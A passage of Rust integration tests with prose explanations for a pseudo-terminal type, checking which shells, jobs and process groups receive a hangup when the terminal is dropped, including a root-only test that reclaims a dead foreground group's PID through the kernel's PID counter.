`in_session` lists the live (not zombie) processes in a session.

```rust
fn in_session(sid: i32) -> Vec<i32> {
    let out = std::process::Command::new("ps").args(["-A", "-o", "pid=,stat="]).output().unwrap();
    let text = String::from_utf8_lossy(&out.stdout);
    let live = text.lines().filter_map(|l| {
        let (pid, state) = l.trim().split_once(char::is_whitespace)?;
        (!state.trim_start().starts_with('Z')).then(|| pid.parse::<i32>().ok()).flatten()
    });
    live.filter(|&pid| unsafe { libc::getsid(pid) } == sid).collect()
}
```

The programs under test announce their PIDs in their output; `marker` finds
the number after the last `tag=`.

```rust
fn marker(out: &str, tag: &str) -> i32 {
    let key = format!("{tag}=");
    let at = out.rfind(&key).unwrap_or_else(|| panic!("no {key} in {out:?}"));
    out[at + key.len()..].chars().take_while(|c| c.is_ascii_digit()).collect::<String>().parse().unwrap()
}
```

`interactive_shell` starts an interactive bash, so that job control behaves
as in a user's shell, and returns it with its PID, checking that it leads
the terminal's session. Its markers are built by `printf` from pieces, so
the shell's echo of the command line can't match them.

```rust
fn interactive_shell() -> (Pty, mpsc::Receiver<Vec<u8>>, i32) {
    let (pty, rx) = spawn(&["/bin/bash", "--norc", "--noprofile", "-i"]);
    pty.write(b"unset HISTFILE; printf 'SH%s=%s;RDY%s\\n' -PID $$ X\n");
    let shell = marker(&collect(&rx, "RDYX"), "SH-PID");
    assert_eq!(session(shell), shell, "the shell leads the terminal's session");
    (pty, rx, shell)
}
```

`temp` gives a unique path in the temporary folder for this test run.

```rust
fn temp(tag: &str) -> std::path::PathBuf {
    static N: std::sync::atomic::AtomicUsize = std::sync::atomic::AtomicUsize::new(0);
    let n = N.fetch_add(1, std::sync::atomic::Ordering::Relaxed);
    let p = std::env::temp_dir().join(format!("pty-test-{tag}-{}-{n}", std::process::id()));
    let _ = std::fs::remove_file(&p);
    p
}
```

`wait_for_text` waits up to `secs` seconds for a file to contain any of
`what`, returning its text either way.

```rust
fn wait_for_text(path: &std::path::Path, what: &[&str], secs: u64) -> String {
    let deadline = Instant::now() + Duration::from_secs(secs);
    loop {
        let text = std::fs::read_to_string(path).unwrap_or_default();
        if what.iter().any(|w| text.contains(w)) || Instant::now() >= deadline {
            return text;
        }
        std::thread::sleep(Duration::from_millis(50));
    }
}
```

##### Closing and judging the outcome

A process expected to keep running is judged `KEEPS_RUNNING_FOR` (1.5 s)
after the close.

```rust
const KEEPS_RUNNING_FOR: Duration = Duration::from_millis(1500);
```

`Closed` is what happened when a terminal was closed: which of the
session's processes were still running when the drop returned; which of
the processes expected to end were still running 3 s after; which of the
processes expected to keep running had ended `KEEPS_RUNNING_FOR` after;
and anything else still running in the terminal's session.

Dropping never waits (`viewer.md`, "Closing"). That is checked by order,
not by a time limit, which a loaded machine can exceed: the drop returned
while a process it could have waited on, one that keeps the terminal open
and doesn't end at the hangup, was still running. A drop that waited for
the shell, its session or the terminal to end would not have returned by
then. Where every process ends at the hangup, nothing is held, and no
order can be checked without racing the hangup; the tests with a process
that keeps running check it.

```rust
struct Closed {
    running_at_return: Vec<i32>,
    keeps: Vec<i32>,
    not_ended: Vec<i32>,
    ended_early: Vec<i32>,
    others: Vec<i32>,
}
```

`close` drops the `Pty` and reports a `Closed`. It waits until every
process in `must_end` has ended (at most 3 s) and at least
`KEEPS_RUNNING_FOR` has passed. Before returning it kills everything left in
the session, and each of `keeps`, so no test leaves processes behind.

```rust
fn close(pty: Pty, shell: i32, must_end: &[i32], keeps: &[i32]) -> Closed {
    let start = Instant::now();
    drop(pty);
    let running_at_return = in_session(shell);
    let deadline = start + Duration::from_secs(3);
    while must_end.iter().any(|&p| !ended(p)) && Instant::now() < deadline {
        std::thread::sleep(Duration::from_millis(50));
    }
    if let Some(rest) = (start + KEEPS_RUNNING_FOR).checked_duration_since(Instant::now()) {
        std::thread::sleep(rest);
    }
    let not_ended: Vec<i32> = must_end.iter().copied().filter(|&p| !ended(p)).collect();
    let ended_early: Vec<i32> = keeps.iter().copied().filter(|&p| ended(p)).collect();
    let others: Vec<i32> =
        in_session(shell).into_iter().filter(|p| !keeps.contains(p) && !must_end.contains(p)).collect();
    for &p in keeps.iter().chain(&not_ended).chain(&others) {
        if !ended(p) {
            unsafe { libc::kill(p, libc::SIGKILL) };
        }
    }
    for p in in_session(shell) {
        unsafe { libc::kill(p, libc::SIGKILL) };
    }
    Closed { running_at_return, keeps: keeps.to_vec(), not_ended, ended_early, others }
}
```

`Closed::assert` checks the outcome: the drop returned while everything
expected to keep running still ran, everything expected to end did,
everything expected to keep running did, and nothing else is left in the
session.

```rust
impl Closed {
    fn assert(&self, what: &str) {
        let waited: Vec<&i32> = self.keeps.iter().filter(|p| !self.running_at_return.contains(p)).collect();
        assert!(waited.is_empty(), "{what}: the drop returned only after {waited:?} had ended (dropping waited)");
        assert!(self.not_ended.is_empty(), "{what}: still running 3 s after the close: {:?}", self.not_ended);
        assert!(
            self.ended_early.is_empty(),
            "{what}: ended within {KEEPS_RUNNING_FOR:?} of the close, but should keep running: {:?}",
            self.ended_early
        );
        assert!(self.others.is_empty(), "{what}: something else still runs in the session: {:?}", self.others);
    }
}
```

##### Shells, foreground programs and jobs

Dropping ends an interactive shell. This fails if the shell outlives the
close, or something else is left in its session.

```rust
#[test]
fn dropping_ends_an_interactive_shell() {
    let (pty, _rx, shell) = interactive_shell();
    // Control: the shell is running.
    assert!(!ended(shell));
    close(pty, shell, &[shell], &[]).assert("the interactive shell");
}
```

Dropping ends the shell's foreground program, a job of its own that doesn't
ignore hangup. This fails if the hangup isn't passed on to the foreground
job.

```rust
#[test]
fn dropping_ends_a_foreground_program() {
    let (pty, rx, shell) = interactive_shell();
    pty.write(b"sh -c 'printf \"FG%s=%s;END%s\\n\" -PID $$ X; exec sleep 30'\n");
    let fg = marker(&collect(&rx, "ENDX"), "FG-PID");
    std::thread::sleep(Duration::from_millis(300));
    // Control: a running foreground job of this terminal's shell that
    // doesn't ignore hangup.
    assert!(!ended(fg));
    assert_eq!(session(fg), shell);
    assert_ne!(pgrp(fg), pgrp(shell), "a job of its own");
    assert_eq!(pgrp(fg), foreground_group(fg), "in the foreground");
    assert!(!ignores_hangup(fg));
    close(pty, shell, &[shell, fg], &[]).assert(&format!("foreground program {fg}"));
}
```

A foreground program that ignores hangup keeps running, while the shell
ends. This fails if closing kills, or sends a signal other than the hangup.

```rust
#[test]
fn dropping_leaves_a_foreground_program_that_ignores_hangup_running() {
    let (pty, rx, shell) = interactive_shell();
    pty.write(b"sh -c 'trap \"\" HUP; printf \"FG%s=%s;END%s\\n\" -PID $$ X; exec sleep 30'\n");
    let fg = marker(&collect(&rx, "ENDX"), "FG-PID");
    std::thread::sleep(Duration::from_millis(300));
    // Control: a running foreground job that ignores hangup.
    assert!(!ended(fg));
    assert_eq!(session(fg), shell);
    assert_ne!(pgrp(fg), pgrp(shell), "a job of its own");
    assert_eq!(pgrp(fg), foreground_group(fg), "in the foreground");
    assert!(ignores_hangup(fg));
    // Control that the hangup was sent: the shell ends.
    close(pty, shell, &[shell], &[fg]).assert(&format!("hangup-ignoring foreground program {fg}"));
}
```

A shell that isn't interactive and ignores hangup keeps running, and so does
the child in its foreground group, which doesn't ignore hangup but which no
hangup reaches. The child sees the terminal closed: its writes start to
fail. This fails if closing signals the foreground group itself, or leaves
the terminal open for the child.

```rust
#[test]
fn dropping_leaves_a_shell_that_ignores_hangup_and_its_foreground_group_running_on_a_closed_terminal() {
    // No job control: a non-interactive sh that ignores hangup leads the
    // session and its process group is the foreground one. A child in
    // that group resets hangup to the default and writes a byte to the
    // terminal every 0.1 s, recording the first write that fails.
    let rec = temp("leader-group-writes");
    let cmd = format!(
        "trap '' HUP; printf 'SH%s=%s;RDY%s\\n' -PID $$ X; \
             perl -e '$SIG{{HUP}} = q(DEFAULT); $| = 1; printf(qq(FG%s=%d;END%s\\n), q(-PID), $$, q(X)); \
             while (defined syswrite(STDOUT, q(.))) {{ select(undef, undef, undef, 0.1) }} \
             open(R, q(>>), $ARGV[0]); print R qq(write=err:), $!+0, qq(\\n); close R; sleep 30' {r} & \
             exec sleep 30",
        r = rec.display()
    );
    let (pty, rx) = spawn(&["/bin/sh", "-c", &cmd]);
    let out = collect(&rx, "ENDX");
    let leader = marker(&out, "SH-PID");
    let child = marker(&out, "FG-PID");
    std::thread::sleep(Duration::from_millis(300));
    // Control: the leader ignores hangup; the child, in the foreground
    // group of the same session, doesn't, and its writes still succeed.
    assert!(!ended(leader) && !ended(child));
    assert_eq!(session(leader), leader, "leads the terminal's session");
    assert_eq!(session(child), leader);
    assert_eq!(pgrp(child), foreground_group(child), "in the foreground");
    assert_eq!(pgrp(child), pgrp(leader), "in the leader's group");
    assert!(ignores_hangup(leader));
    assert!(!ignores_hangup(child));
    assert!(!rec.exists(), "control: the child's writes succeed while the terminal is open");
    let closed = close(pty, leader, &[], &[leader, child]);
    let got = std::fs::read_to_string(&rec).unwrap_or_default();
    let _ = std::fs::remove_file(&rec);
    closed.assert(&format!("hangup-ignoring session leader {leader} and its foreground child {child}"));
    // Control that the terminal was closed: the child's write fails.
    assert!(got.starts_with("write=err:"), "the foreground child {child} should see the terminal closed (a write fails): {got:?}");
}
```

Dropping ends a background job that doesn't ignore hangup. This fails if
the hangup isn't passed on to background jobs.

```rust
#[test]
fn dropping_ends_a_background_job() {
    let (pty, rx, shell) = interactive_shell();
    pty.write(b"sh -c 'printf \"BG%s=%s;END%s\\n\" -PID $$ X; exec sleep 30' &\n");
    let job = marker(&collect(&rx, "ENDX"), "BG-PID");
    std::thread::sleep(Duration::from_millis(300));
    // Control: a running background job of this terminal's shell.
    assert!(!ended(job));
    assert_eq!(session(job), session(shell));
    assert_ne!(pgrp(job), pgrp(shell), "a job of its own");
    assert_ne!(pgrp(job), foreground_group(job), "in the background");
    assert!(!ignores_hangup(job));
    close(pty, shell, &[shell, job], &[]).assert(&format!("background job {job}"));
}
```

A background job that ignores hangup keeps running, while its sibling,
which doesn't, ends. This fails if closing kills jobs rather than letting
the hangup reach them.

```rust
#[test]
fn dropping_leaves_a_background_job_that_ignores_hangup_running() {
    let (pty, rx, shell) = interactive_shell();
    pty.write(b"sh -c 'trap \"\" HUP; printf \"BG%s=%s;END%s\\n\" -PID $$ X; exec sleep 30' &\n");
    let job = marker(&collect(&rx, "ENDX"), "BG-PID");
    // A sibling job that doesn't ignore hangup.
    pty.write(b"sh -c 'printf \"SB%s=%s;END%s\\n\" -PID $$ Y; exec sleep 30' &\n");
    let sibling = marker(&collect(&rx, "ENDY"), "SB-PID");
    std::thread::sleep(Duration::from_millis(300));
    // Control: two running background jobs, one ignoring hangup.
    for p in [job, sibling] {
        assert!(!ended(p));
        assert_eq!(session(p), session(shell));
        assert_ne!(pgrp(p), pgrp(shell), "a job of its own");
        assert_ne!(pgrp(p), foreground_group(p), "in the background");
    }
    assert!(ignores_hangup(job));
    assert!(!ignores_hangup(sibling));
    // Control that the hangup was sent and passed on: the shell and the
    // sibling job end.
    close(pty, shell, &[shell, sibling], &[job]).assert(&format!("hangup-ignoring background job {job}"));
}
```

A disowned job keeps running, while a job started after the disown ends.
This fails if closing signals every process in the session rather than
leaving that to the shell.

```rust
#[test]
fn dropping_leaves_a_disowned_job_running() {
    let (pty, rx, shell) = interactive_shell();
    pty.write(b"sh -c 'printf \"BG%s=%s;END%s\\n\" -PID $$ X; exec sleep 30' &\n");
    let job = marker(&collect(&rx, "ENDX"), "BG-PID");
    pty.write(b"jobs; printf 'END%s\\n' Y\n");
    let before = collect(&rx, "ENDY");
    pty.write(b"disown -a; jobs; printf 'END%s\\n' Z\n");
    let after = collect(&rx, "ENDZ");
    // A sibling job, started after the disown, so still the shell's.
    pty.write(b"sh -c 'printf \"SB%s=%s;END%s\\n\" -PID $$ W; exec sleep 30' &\n");
    let sibling = marker(&collect(&rx, "ENDW"), "SB-PID");
    pty.write(b"jobs; printf 'END%s\\n' V\n");
    let listed = collect(&rx, "ENDV");
    std::thread::sleep(Duration::from_millis(300));
    // Control: it was a job, the shell no longer lists it, and it runs on
    // in this terminal's session; the sibling is listed.
    assert!(before.contains("Running"), "{before:?}");
    assert!(!after.contains("Running"), "{after:?}");
    assert!(listed.contains("Running"), "{listed:?}");
    for p in [job, sibling] {
        assert!(!ended(p));
        assert_eq!(session(p), session(shell));
        assert!(!ignores_hangup(p));
    }
    // Control that the hangup was sent and passed on: the shell and the
    // sibling job end.
    close(pty, shell, &[shell, sibling], &[job]).assert(&format!("disowned job {job}"));
}
```

A program that moves into a process group of its own is part of neither the
shell's jobs nor the foreground group, so no hangup reaches it and it keeps
running, while its parent in the foreground ends. This fails if closing
signals by session rather than leaving it to the hangup.

```rust
#[test]
fn dropping_leaves_a_program_that_started_its_own_process_group_running() {
    let (pty, rx, shell) = interactive_shell();
    // A foreground program whose child moves to a new process group
    // (setpgid, not setsid) and waits. Neither the shell's jobs nor the
    // foreground group include it, so no hangup reaches it. The program is
    // a perl script in a file, so the line typed to the shell is short and
    // has nothing to quote. (Typed as a `perl -e` one-liner, it once failed
    // here with a perl syntax error whose cause wasn't found.)
    let script = std::env::temp_dir().join(format!("pty-test-own-group-{}-{}.pl", std::process::id(), shell));
    std::fs::write(
        &script,
        "if (!fork) { setpgrp(0, 0); printf(\"OG-PID=%d;PP-PID=%d;ENDX\\n\", $$, getppid()); sleep 30; exit } wait;\n",
    )
    .unwrap();
    pty.write(format!("perl {}\n", script.display()).as_bytes());
    let out = collect(&rx, "ENDX");
    let _ = std::fs::remove_file(&script);
    let own = marker(&out, "OG-PID");
    let parent = marker(&out, "PP-PID");
    std::thread::sleep(Duration::from_millis(300));
    // Control: running in this terminal's session, leading a group that
    // is neither the shell's nor the foreground one; its parent is the
    // foreground program.
    assert!(!ended(own) && !ended(parent));
    assert_eq!(session(own), session(shell));
    assert_eq!(pgrp(own), own);
    assert_ne!(pgrp(own), pgrp(shell));
    assert_ne!(pgrp(own), foreground_group(own));
    assert_eq!(stat(own).unwrap().1, parent);
    assert_eq!(pgrp(parent), foreground_group(parent), "the parent is in the foreground");
    assert!(!ignores_hangup(own) && !ignores_hangup(parent));
    // Control that the hangup was sent: the shell and the foreground
    // parent end.
    close(pty, shell, &[shell, parent], &[own]).assert(&format!("own-group program {own}"));
}
```

A program that has left the session with `setsid` gets no signal at all,
and keeps running. This fails if closing signals anything outside the
terminal's session.

```rust
#[test]
fn dropping_signals_nothing_outside_the_session() {
    let (pty, rx, shell) = interactive_shell();
    // A program that leaves the session (setsid) and records any hangup
    // or termination signal it gets. macOS has no `setsid` command, so
    // perl does it, forking first as the command does, since a job is its
    // group's leader and a leader can't start a session.
    let record = std::env::temp_dir().join(format!("pty-test-signals-{}-{}", std::process::id(), shell));
    let _ = std::fs::remove_file(&record);
    let cmd = format!(
        "perl -MPOSIX -e 'fork and exit; POSIX::setsid() > 0 or die; exec @ARGV' sh -c 'trap \"echo HUP >> {r}\" HUP; trap \"echo TERM >> {r}\" TERM; \
             printf \"OS%s=%s;END%s\\n\" -PID $$ X; while :; do sleep 0.1; done' &\n",
        r = record.display()
    );
    pty.write(cmd.as_bytes());
    let outside = marker(&collect(&rx, "ENDX"), "OS-PID");
    std::thread::sleep(Duration::from_millis(300));
    // Control: running, in a session of its own, not ignoring hangup.
    assert!(!ended(outside));
    assert_eq!(session(outside), outside);
    assert_ne!(session(outside), shell);
    assert!(!ignores_hangup(outside));
    // Control that the hangup was sent: the shell ends.
    let closed = close(pty, shell, &[shell], &[]);
    let alive = !ended(outside);
    let got = std::fs::read_to_string(&record).unwrap_or_default();
    for p in in_session(outside) {
        unsafe { libc::kill(p, libc::SIGKILL) };
    }
    let _ = std::fs::remove_file(&record);
    closed.assert("the shell");
    assert!(alive, "the program outside the session {outside} ended");
    assert!(got.is_empty(), "the program outside the session was signalled: {got:?}");
}
```

##### A dead foreground group's id, reused

Once every member of the terminal's foreground group has gone, the terminal
still reports that group's id, and an unrelated process may later be given
it as its PID, session and group. Closing the terminal must not signal that
process. The test fails if closing signals the terminal's foreground group
by its id, as `MasterPty::process_group_leader` reports it.

To arrange this, the test empties the foreground group of a shell that
ignores hangup (so only the `Pty` itself could signal the group), then starts
`HANGUP_RECORDER`, a Python program that records every hangup it gets, with
exactly that PID. Choosing a PID needs root; without it, or if the PID can't
be had, the test reports that it skipped and checked nothing.

```rust
const HANGUP_RECORDER: &str = r#"
import os, signal, sys, time
rec = sys.argv[1]
def note(line):
    with open(rec, "a") as f:
        f.write(line + "\n")
signal.signal(signal.SIGHUP, lambda s, f: note("HUP pid=%d sid=%d pgrp=%d" % (os.getpid(), os.getsid(0), os.getpgrp())))
note("ready")
while True:
    time.sleep(0.1)
"#;
```

The test reads as its steps: empty the foreground group, start the
recorder with the group's id, check it, close the terminal, and check that
the recorder got no hangup, though it records one sent to it directly.

```rust
#[test]
fn dropping_signals_no_unrelated_process_that_reuses_a_dead_foreground_groups_id() {
    // The reviewer's finding: once every member of the terminal's
    // foreground group has gone, the terminal still reports that group's
    // ID, and an unrelated process may later hold it as its PID, session
    // and group. Closing the terminal must not signal it.
    if !cfg!(target_os = "linux") || unsafe { libc::geteuid() } != 0 {
        eprintln!("\n*** SKIPPED dropping_signals_no_unrelated_process_that_reuses_a_dead_foreground_groups_id: not root on Linux, so the PID can't be chosen (needs /proc/sys/kernel/ns_last_pid). NOTHING WAS CHECKED. ***\n");
        return;
    }
    let _alone = pid_counter_lock();
    let (pty, rx, shell) = interactive_shell();
    let (group, moved) = leave_the_foreground_group_empty(&pty, &rx, shell);

    // An unrelated program takes the ID as its PID, session and group.
    let script = temp("hangup-recorder.py");
    std::fs::write(&script, HANGUP_RECORDER).unwrap();
    let rec = temp("hangup-record");
    let (started, attempts) = start_unrelated_with_pid(group, &script, &rec);
    let mut unrelated = match started {
        Ok(child) => {
            eprintln!("dead-group reuse: PID {group} obtained on attempt {attempts}");
            child
        }
        Err(why) => {
            close(pty, shell, &[], &[]);
            let _ = std::fs::remove_file(&script);
            eprintln!("\n*** SKIPPED dropping_signals_no_unrelated_process_that_reuses_a_dead_foreground_groups_id: {why} (after {attempts} attempt(s)). NOTHING WAS CHECKED. ***\n");
            return;
        }
    };
    let pid = unrelated.id() as i32;
    check_the_unrelated_program(&pty, pid, group, shell, &rec);

    // Close the terminal; `close` waits `KEEPS_RUNNING_FOR` (1.5 s).
    let closed = close(pty, shell, &[], &[]);
    let got = std::fs::read_to_string(&rec).unwrap_or_default();
    let hangups: Vec<&str> = got.lines().filter(|l| l.starts_with("HUP")).collect();

    let records = records_a_hangup_sent_to_it(pid, &rec, got.lines().count());
    let _ = unrelated.kill();
    let _ = unrelated.wait();
    let _ = std::fs::remove_file(&script);
    let _ = std::fs::remove_file(&rec);

    assert!(
        closed.running_at_return.contains(&moved),
        "the drop returned only after perl {moved}, which keeps the terminal open, had ended (dropping waited)"
    );
    assert!(records, "control: the unrelated program records a hangup sent to it");
    assert!(
        hangups.is_empty(),
        "closing the terminal signalled an unrelated process {pid} (outside the session {shell}) that reused the dead foreground group's ID: {hangups:?}"
    );
}
```

`leave_the_foreground_group_empty` makes the shell ignore hangup, then runs
a pipeline whose group leader exits while the job keeps the foreground, and
returns the group's id once no process has it. Its controls: the terminal
and the shell both report that group as the foreground one, it isn't the
shell's, the shell ignores hangup, and the group has no members.

```rust
fn leave_the_foreground_group_empty(pty: &Pty, rx: &mpsc::Receiver<Vec<u8>>, shell: i32) -> (i32, i32) {
    // A shell that ignores hangup passes none on to its jobs, so only the
    // `Pty` itself can signal the group.
    pty.write(b"trap '' HUP; printf 'TR%s\\n' -SET\n");
    let _ = collect(rx, "TR-SET");
    // A pipeline: `true` leads the job's group and exits; perl leaves the
    // group for one of its own and keeps the job running, so the shell
    // doesn't take the foreground back and the group is left empty.
    pty.write(
        b"true | perl -e '$g = getpgrp(); setpgrp(0, 0); printf(qq(DG%s=%d;MV=%d;OWN=%d;END%s\\n), q(-ID), $g, $$, getpgrp(), q(X)); sleep 30'\n",
    );
    let out = collect(rx, "ENDX");
    let group = marker(&out, "DG-ID");
    let moved = marker(&out, "MV");
    // Wait for the shell to reap `true`, so the ID is free.
    let deadline = Instant::now() + Duration::from_secs(5);
    while std::path::Path::new(&format!("/proc/{group}")).exists() && Instant::now() < deadline {
        std::thread::sleep(Duration::from_millis(20));
    }
    std::thread::sleep(Duration::from_millis(200));

    // Controls: the terminal's foreground group is `group`, as the `Pty`
    // reads it, and it has no members (no process has the ID, and the
    // group can't be signalled).
    let reported = pty.master.process_group_leader();
    assert_eq!(reported, Some(group), "control: tcgetpgrp on the master reports the job's group");
    assert_eq!(foreground_group(shell), group, "control: the shell's tpgid is the job's group");
    assert_ne!(group, pgrp(shell), "control: the job's group isn't the shell's");
    assert!(ignores_hangup(shell), "control: the shell ignores hangup");
    assert!(!std::path::Path::new(&format!("/proc/{group}")).exists(), "control: no process has PID {group}");
    let probe = unsafe { libc::kill(-group, 0) };
    assert_eq!(
        (probe, std::io::Error::last_os_error().raw_os_error()),
        (-1, Some(libc::ESRCH)),
        "control: group {group} has no members"
    );
    assert_eq!(pgrp(moved), moved, "control: perl left the group for its own");
    assert_eq!(session(moved), shell, "control: perl stays in the terminal's session");
    (group, moved)
}
```

`start_unrelated_with_pid` starts the recorder, in a session of its own,
with the PID `want`. It writes to `/proc/sys/kernel/ns_last_pid` (root
only) and retries, up to 50 times, while something else takes the PID
first. It returns the child, or why it couldn't, and the attempts made.

Writing `ns_last_pid` moves the system's PID counter back, and every
process started after it takes the next free PID above it, so recently
freed PIDs come round again at once, to any process on the machine. The
other tests, which run alongside this one, judge processes by PID (`ended`,
`in_session`): a shell that had just ended, its PID given at once to a new
`ps`, read as still running, and a process another test watched could be
mistaken for one in its session. So the counter is put back where it was
(or later, if it has moved on) after each attempt (B25, B38: three runs of
the `dropping_` tests at once, beside a loaded machine, failed in 6 of 18
with this test among them, "still running 3 s after the close" and "no
process has PID", and in none of 24 without it, nor in 18 once the counter
was put back). The rewind still spans the start of one program;
a process another test starts in that moment can still take a freed PID.

The counter is the PID namespace's, shared by every process on the
machine, so two runs of this test at once (two test runs side by side,
or another worktree's) could still collide: one run's rewind let a
process take the PID the other had just freed, between its freeing and
its check ("control: no process has PID 3457", 1 of 8 runs of the suite
four at a time). So both tests that move the counter (this one and
`the_pid_counter_is_put_back_when_the_start_panics`) hold an exclusive
lock, a `flock` on `/tmp/mako-ns-last-pid.lock` (`pid_counter_lock`),
for their whole run, once they know they can run: one run at a time
frees, checks and rewinds (10 of 10 runs four at a time once it did).
The path is `/tmp` itself, not `TMPDIR`, so every run on the machine
shares it. It is opened without following a symbolic link there, and
refused unless it is a plain file of this user's, so a file someone else
put there first can't be used. A held lock is tried again every 100 ms
for 120 s, and then the test fails saying so, rather than hanging the
run. A build without the lock (an older branch) running beside it still
doesn't take it.

```rust
fn start_unrelated_with_pid(
    want: i32,
    script: &std::path::Path,
    rec: &std::path::Path,
) -> (Result<std::process::Child, String>, usize) {
    use std::os::unix::process::CommandExt;
    const ATTEMPTS: usize = 50;
    for attempt in 1..=ATTEMPTS {
        let mut cmd = std::process::Command::new("/usr/bin/env");
        cmd.args(["python3", script.to_str().unwrap(), rec.to_str().unwrap()])
            .stdin(std::process::Stdio::null())
            .stdout(std::process::Stdio::null())
            .stderr(std::process::Stdio::null());
        // SAFETY: setsid is async-signal-safe.
        unsafe {
            cmd.pre_exec(|| if libc::setsid() == -1 { Err(std::io::Error::last_os_error()) } else { Ok(()) });
        }
        let spawned = match with_pid_counter_at(want - 1, || cmd.spawn()) {
            Ok(spawned) => spawned,
            Err(e) => return (Err(format!("can't write {LAST_PID}: {e}")), attempt),
        };
        let mut child = match spawned {
            Ok(c) => c,
            Err(e) => return (Err(format!("can't start python3: {e}")), attempt),
        };
        if child.id() as i32 == want {
            return (Ok(child), attempt);
        }
        let _ = child.kill();
        let _ = child.wait();
    }
    (Err(format!("PID {want} was taken by something else in each of {ATTEMPTS} attempts")), ATTEMPTS)
}
```

`with_pid_counter_at` runs `start` with the PID counter moved back to
`to`, and puts it back after (`last_pid` reads it), or gives the error that
kept it from being moved. The putting back is a guard's (`PutBack`), made
before the counter is moved, so it happens as the guard drops: when
`start` returns, and when it panics.

```rust
const LAST_PID: &str = "/proc/sys/kernel/ns_last_pid";

struct PidCounterLock(std::fs::File);

impl Drop for PidCounterLock {
    fn drop(&mut self) {
        use std::os::fd::AsRawFd;
        // SAFETY: the file's own descriptor, open for as long as `self`.
        unsafe { libc::flock(self.0.as_raw_fd(), libc::LOCK_UN) };
    }
}

fn pid_counter_lock() -> PidCounterLock {
    use std::os::fd::AsRawFd;
    use std::os::unix::fs::{MetadataExt, OpenOptionsExt};
    const PATH: &str = "/tmp/mako-ns-last-pid.lock";
    const TRIES: usize = 1_200;
    let file = std::fs::OpenOptions::new()
        .create(true)
        .append(true)
        .mode(0o600)
        .custom_flags(libc::O_NOFOLLOW)
        .open(PATH)
        .unwrap_or_else(|e| panic!("open the PID counter's lock {PATH} (a symbolic link there isn't followed): {e}"));
    let meta = file.metadata().unwrap_or_else(|e| panic!("read {PATH}'s metadata: {e}"));
    // SAFETY: geteuid can't fail.
    let me = unsafe { libc::geteuid() };
    assert!(
        meta.is_file() && meta.uid() == me,
        "{PATH} isn't a file of this user's (uid {}, not {me}): remove it, or find who made it",
        meta.uid()
    );
    for _ in 0..TRIES {
        // SAFETY: the file's own descriptor, open for as long as the lock.
        if unsafe { libc::flock(file.as_raw_fd(), libc::LOCK_EX | libc::LOCK_NB) } == 0 {
            return PidCounterLock(file);
        }
        let error = std::io::Error::last_os_error();
        assert_eq!(error.raw_os_error(), Some(libc::EWOULDBLOCK), "take the PID counter's lock {PATH}: {error}");
        std::thread::sleep(Duration::from_millis(100));
    }
    panic!("the PID counter's lock {PATH} was held by another process for {} s: is a test run stuck?", TRIES / 10)
}

fn last_pid() -> Option<i32> {
    std::fs::read_to_string(LAST_PID).ok().and_then(|t| t.trim().parse::<i32>().ok())
}

// Puts the PID counter back as it drops: where it was when the guard was
// made, or later, if it has moved on since.
struct PutBack(Option<i32>);

impl Drop for PutBack {
    fn drop(&mut self) {
        if let (Some(b), Some(now)) = (self.0, last_pid()) {
            let _ = std::fs::write(LAST_PID, format!("{}", b.max(now)));
        }
    }
}

fn with_pid_counter_at<T>(to: i32, start: impl FnOnce() -> T) -> std::io::Result<T> {
    let _put_back = PutBack(last_pid());
    std::fs::write(LAST_PID, format!("{to}"))?;
    Ok(start())
}
```

The counter is put back however `start` ends, a panic included: a panic
between the rewind and the putting back would leave every later process
on the machine taking recently freed PIDs (the review of T22). The test
moves the counter well back (10,000 PIDs, so the few processes other tests
start in the meantime can't carry it back up past where it was) and
panics in `start`; afterwards the counter must be where it was or later.
If it isn't, the test puts it back itself before failing, so the other
tests aren't disturbed by its failure. Skipped, saying so, where the
counter can't be written (not root).

```rust
#[test]
fn the_pid_counter_is_put_back_when_the_start_panics() {
    if last_pid().is_none() {
        eprintln!("\n*** SKIPPED the_pid_counter_is_put_back_when_the_start_panics: can't read {LAST_PID}. NOTHING WAS CHECKED. ***\n");
        return;
    }
    let _alone = pid_counter_lock();
    let Some(before) = last_pid() else {
        panic!("{LAST_PID} could be read, and then not");
    };
    let to = before.saturating_sub(10_000).max(1);
    let ended = std::panic::catch_unwind(|| with_pid_counter_at::<()>(to, || panic!("between the rewind and the putting back")));
    let now = last_pid();
    if now.is_some_and(|n| n < before) {
        let _ = std::fs::write(LAST_PID, format!("{before}"));
    }
    match ended {
        Ok(Err(e)) => {
            eprintln!("\n*** SKIPPED the_pid_counter_is_put_back_when_the_start_panics: can't write {LAST_PID}: {e}. NOTHING WAS CHECKED. ***\n");
        }
        Ok(Ok(())) => panic!("control: the start should have panicked"),
        Err(_) => assert!(now.is_some_and(|n| n >= before), "the counter is put back: it was {before}, moved to {to}, now {now:?}"),
    }
}
```

`check_the_unrelated_program` checks the recorder before the close: it has
its handler in place, holds the dead group's id as PID, session and group,
is outside the terminal's session and the browser's group, catches hangup
rather than ignoring it, and the terminal still reports the same group. On
a failed control, the recorder is killed before the panic; the terminal's
session is cleaned up as the `Pty` drops.

```rust
fn check_the_unrelated_program(pty: &Pty, pid: i32, group: i32, shell: i32, rec: &std::path::Path) {
    let ready = wait_for_text(rec, &["ready"], 5);
    let ok_ready = ready.lines().any(|l| l == "ready");
    let s = stat(pid);
    let catches = catches_hangup(pid);
    let ignores = ignores_hangup(pid);
    let still = pty.master.process_group_leader();
    let check = |cond: bool, what: &str| {
        if !cond {
            unsafe { libc::kill(pid, libc::SIGKILL) };
            panic!("control failed: {what} (stat {s:?}, record {ready:?})");
        }
    };
    check(ok_ready, "the unrelated program started and installed its handler");
    check(pid == group, "its PID is the dead group's ID");
    check(matches!(s, Some((_, _, g, sid, _)) if g == group && sid == group), "its session and group are that ID");
    check(group != shell, "it is outside the terminal's session");
    check(group != unsafe { libc::getpgrp() }, "it isn't in the browser's group");
    check(catches && !ignores, "it catches hangup and doesn't ignore it");
    check(still == Some(group), "the terminal still reports the dead group as foreground");
}
```

`catches_hangup` reads the process's caught-signal mask.

```rust
fn catches_hangup(pid: i32) -> bool {
    hangup_in_mask(pid, "caught")
}
```

`records_a_hangup_sent_to_it` is the control that the recorder works after
the close: it sends the recorder a hangup directly and waits up to 3 s for
a new `HUP` line after the first `before` lines of its record.

```rust
fn records_a_hangup_sent_to_it(pid: i32, rec: &std::path::Path, before: usize) -> bool {
    unsafe { libc::kill(pid, libc::SIGHUP) };
    let deadline = Instant::now() + Duration::from_secs(3);
    while Instant::now() < deadline {
        let now = std::fs::read_to_string(rec).unwrap_or_default();
        if now.lines().skip(before).any(|l| l.starts_with("HUP")) {
            return true;
        }
        std::thread::sleep(Duration::from_millis(50));
    }
    false
}
```

##### Closing types nothing

